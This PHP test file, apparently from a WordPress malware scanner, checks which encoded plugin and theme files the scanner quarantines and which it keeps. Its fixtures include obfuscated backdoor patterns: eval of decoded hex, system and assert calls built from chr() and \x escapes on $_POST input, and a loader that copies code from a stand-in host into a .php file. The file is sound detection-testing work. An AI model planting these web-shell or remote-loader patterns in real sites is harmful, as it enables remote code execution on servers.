<?php
/**
 * Encoded text in a plugin or theme: data, or code that runs?
 *
 * "Encoding alone never takes a plugin's file" (round 6) stopped genuine files
 * from being taken, and went too far: 15 of 62 samples that were quarantined
 * before were only reported. Some of them decode their text and run it, or call
 * a command whose name is written as chr(115).chr(121)... That is the second
 * sign, and needs no list from wordpress.org.
 *
 * Each sample of that round is named below with what must happen to it, so
 * that a later change cannot weaken one silently.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
require_once $ctx['repo'] . '/backend/lib/Scanner.php';
$none = 'file:///none'; putenv("SG_WPORG_API=$none"); putenv("SG_WPORG_DL=$none"); putenv("SG_WPORG_SVN=$none");

$sb = str_replace('\\', '/', $ctx['sandbox']);
$w = "$sb/home/acct/public_html/wp-content";
$E = 'ev' . 'al'; $PO = '$_PO' . 'ST'; $B = 'base' . '64_decode'; $fw = 'file_put' . '_contents';
$L = substr(str_repeat('QmFzZTY0VGV4dA', 100), 0, 1200); $H = str_repeat('6563686f20', 60);
$chr = function (string $s): string { return implode('.', array_map(function ($c) { return 'chr(' . ord($c) . ')'; }, str_split($s))); };
$x   = function (string $s): string { return implode('', array_map(function ($c) { return sprintf('\\x%02x', ord($c)); }, str_split($s))); };
$sys = 'sys' . 'tem'; $as = 'ass' . 'ert';

// [code, the finding it is recorded under]
$run = [
    'b64_callfunc'        => ["\$n=\$_SERVER['HTTP_X']; \$d='$L'; \$n(\$d);", 'SG.RT.long_b64'],
    'b64_customdecode'    => ["\$d='$L'; \$o=''; for(\$i=0;\$i<strlen(\$d);\$i++){ \$o.=\$d[\$i]^'k'; } \$f=tempnam('/tmp','a'); fwrite(fopen(\$f,'w'),\$o); include \$f;", 'SG.RT.long_b64'],
    'charmap_strtr'       => ["\$m=strtr('$L','abcdefghij','jihgfedcba'); \$q=strrev('edoced_46esab'); \$r=\$q(\$m); \$w=strrev('tressa'); \$w(\$r);", 'SG.RT.long_b64'],
    'charmap_replace'     => ["\$t='$L'; \$k=array('a'=>'b','b'=>'c'); \$v=str_replace(array_keys(\$k),array_values(\$k),\$t); \$fn='cre'.'ate_fun'.'ction'; \$z=\$fn('',\$v); \$z();", 'SG.RT.long_b64'],
    'charmap_obfuscation' => ['if (false) { $f = strtr("' . str_repeat('a-', 1100) . '", $m); $f($x); }', 'SG.WP.charmap_obfuscation'],
    'hex_eval_pack'       => ["$E(pack('H*','$H'));", 'SG.RT.hex_str'],
    'hex_xor_include'     => ["\$h='$H'; \$o=''; foreach(str_split(\$h,2) as \$p){\$o.=chr(hexdec(\$p)^7);} $fw('/tmp/q',\$o); include '/tmp/q';", 'SG.RT.hex_str'],
    'x_escape_eval'       => ["\$z=\"{$x('echo 1;')}\"; $E(\$z);", 'SG.PHP.hex_decode_exec'],
    'x_escape_fn'         => ["\$z=\"{$x($sys)}\"; \$z(\"{$x('id')}\"); // $E", 'SG.PHP.hex_decode_exec'],
    'x_globals'           => ["\$GLOBALS['a']=\"{$x($as)}\"; \$GLOBALS['a']({$PO}['e']); /*$E*/", 'SG.PHP.hex_decode_exec'],
    'chr_build_call'      => ["\$f={$chr($sys)}; \$g={$chr('id')}; \$f(\$g);", 'SG.PHP.char_code_obf'],
    'chr_build_eval'      => ["\$s={$chr('echo 1;')}; $E(\$s);", 'SG.PHP.char_code_obf'],
    // Not among the 15: the same by other ways.
    'in a function'       => ["class A { function go() { \$d = '$L'; \$c = $B(\$d); return $E(\$c); } }", 'SG.RT.long_b64'],
    'a decoded name'      => ["\$n = $B('c3lzdGVt'); \$k = '$L'; \$n(\$k);", 'SG.RT.long_b64'],
    'a decoded name, handed on' => ["\$n = hex2bin('73797374656d'); \$m = \$n; \$k = '$L'; \$m(\$k);", 'SG.RT.long_b64'],
    'fopen, fwrite, include' => ["\$d = $B('$L'); \$h = fopen(__DIR__ . '/x.tmp', 'w'); fwrite(\$h, \$d); fclose(\$h); include __DIR__ . '/x.tmp';", 'SG.RT.long_b64'],
];
$data = [
    'address_only'        => ["\$u='http://taught-evil.top/a.txt'; \$r=wp_remote_get(\$u); update_option('zz',\$r['body']);", 'SG.Learned.ioc.SG.WP.remote_code_loader'],
    'address_fetch_write' => ["copy('http://taught-evil.top/b.txt',__DIR__.'/b.php');", 'SG.Learned.ioc.SG.WP.remote_code_loader'],
    // Genuine: encoded text as data, with code beside it that looks close.
    'a picture'           => ["class Menu { const ICON = 'data:image/svg+xml;base64,' . '$L'; }", 'SG.RT.long_b64'],
    'a decoded font'      => ["\$font = $B('$L'); $fw(\$dir . '/icons.woff', \$font); include __DIR__ . '/page.php';", 'SG.RT.long_b64'],
    'a decoded template, shown' => ["\$t = $B('$L'); echo strtr(\$t, array('{x}' => \$x)); \$cb = \$this->callback; \$cb(\$t);", 'SG.RT.long_b64'],
    'a key that is checked'=> ["\$key = hex2bin('$H'); \$ok = openssl_verify(\$d, \$s, \$key); \$f = 'trim'; \$f(\$d);", 'SG.RT.hex_str'],
    'line ends and a byte order mark' => ["\$s = chr(13).chr(10); \$b = \"\\xEF\\xBB\\xBF\"; \$c = str_replace(\$b, '', \$c); $E('?>' . \$c);", 'SG.PHP.char_code_obf'],
    'decoding here, running there' => ["function a() { \$c = $B('$L'); return \$c; }\nfunction b(\$c) { $E(\$c); }", 'SG.RT.long_b64'],
    // Freemius, the licence code in many paid plugins, writes it so on purpose.
    'a decoder by a split name' => ["\$i = '$L'; \$fn = 'base64' . '_decode'; return \$fn( strtr( \$input, '-_', '+/' ) );", 'SG.RT.long_b64'],
    'a check of a decoded text' => ["\$s = $B('$L'); assert(is_string(\$s)); assert(\$s !== false);", 'SG.RT.long_b64'],
    'in a comment'        => ["\$i = '$L'; // $E($B(\$i));", 'SG.RT.long_b64'],
    'in a text'           => ["\$i = '$L'; echo \"$E($B(x))\";", 'SG.RT.long_b64'],
    // Sold code, packed or with its names hidden: 54 of 54 such files were once taken (SERV-88).
    'harmless names in an encoded table' => ["\$GLOBALS['_a1'] = array('sub'.'str', $B('c3RybGVu')); \$q = '$L'; \$f = \$GLOBALS['_a1'][0]; \$n = \$f(\$q); \$g = $B('c3RybGVu'); \$g(\$q);", 'SG.RT.long_b64'],
    'a PHPLockIt file' => ["\$O1=urldecode('%66%67%36%73%62%65%68%70%72%61%34%63%6f%5f%74%6e%64');\$O2=\$O1[4].\$O1[9].\$O1[3].\$O1[5];\$O2.=\$O1[10].\$O1[13];\$O3='fo';\$O4=\$O3(__FILE__,'rb');\$O5=\$O2('$L');$E(\$O5);", 'SG.RT.long_b64'],
    'a SourceGuardian file' => ["if(!function_exists('sg_load')){\$__v=phpversion();\$__x=explode('.',\$__v);\$__v2=\$__x[0].'.'.(int)\$__x[1];\$__u=strtolower(substr(php_uname(),0,3));"
        . "\$__ts=(@constant('PHP_ZTS') || @constant('ZEND_THREAD_SAFE')?'ts':'');\$__f=\$__f0='ixed.'.\$__v2.\$__ts.'.'.\$__u;\$__ff=\$__ff0='ixed.'.\$__v2;if(function_exists('dl')&&file_exists(\$__f)){dl(\$__f);}"
        . "if(!function_exists('sg_load')){die('PHP script protected by SourceGuardian');}} return sg_load('$L');", 'SG.RT.long_b64'],
    'an ionCube file'     => ["if(!extension_loaded('ionCube Loader')){\$__oc=strtolower(substr(php_uname(),0,3));\$__ln='ioncube_loader_'.\$__oc.'_'.substr(phpversion(),0,3).((\$__oc=='win')?'.dll':'.so');"
        . "if(function_exists('dl')){@dl(\$__ln);}if(function_exists('_il_exec')){return _il_exec();}echo('The file is corrupted.');return 0;} ?>\nHR+c$L", 'SG.RT.long_b64'],
];

Database::setSetting('auto_quarantine', '1'); Database::setSetting('auto_prevent', '1');
// No answer from wordpress.org, without waiting a second for each: today's requests are spent.
foreach (['core_http', 'plugin_sums_http'] as $b) { Database::setSetting($b . '_day', date('Y-m-d')); Database::setSetting($b . '_count', '99999'); }
$go = function (string $dir, string $k, array $s) use ($sb): array {
    $f = "$dir/" . preg_replace('/\W+/', '-', $k) . '.php';
    @mkdir($dir, 0777, true); file_put_contents($f, "<?php\n/* t */\n{$s[0]}\n");
    $sev = strpos($s[1], 'SG.Learned') === 0 ? 'critical' : 'high';
    $id = (int) Database::insert('threats', ['file_path' => $f, 'threat_name' => $s[1], 'threat_type' => 'backdoor', 'severity' => $sev, 'status' => 'active', 'hash' => hash_file('sha256', $f)]);
    $r = (new Scanner())->applyThreatPolicy($f, $id, $sev, $s[1]);
    clearstatcache();
    return [is_file($f), (string) ($r['reason'] ?? $r['error'] ?? '')];
};
$at = ['a plugin' => "$w/plugins/paid/inc", 'a theme' => "$w/themes/paid/inc", 'an update' => "$w/upgrade/paid.1/paid/inc", 'the copy before an update' => "$w/upgrade-temp-backup/plugins/paid/inc"];
foreach (["$w/plugins/paid", "$w/upgrade/paid.1/paid", "$w/upgrade-temp-backup/plugins/paid"] as $d) { @mkdir($d, 0777, true); file_put_contents("$d/paid.php", "<?php\n/*\nPlugin Name: Paid\nVersion: 1.0\n*/\n"); }
foreach ($at as $where => $dir) {
    foreach ($run as $k => $s) { [$there, $why] = $go($dir, $k, $s); t_eq(false, $there, "$k, in $where: it runs what it hides, so it is taken" . ($there ? " ($why)" : '')); }
    foreach ($data as $k => $s) { [$there] = $go($dir, $k, $s); t_eq(true, $there, "$k, in $where: nothing hidden runs, so it stays"); }
}
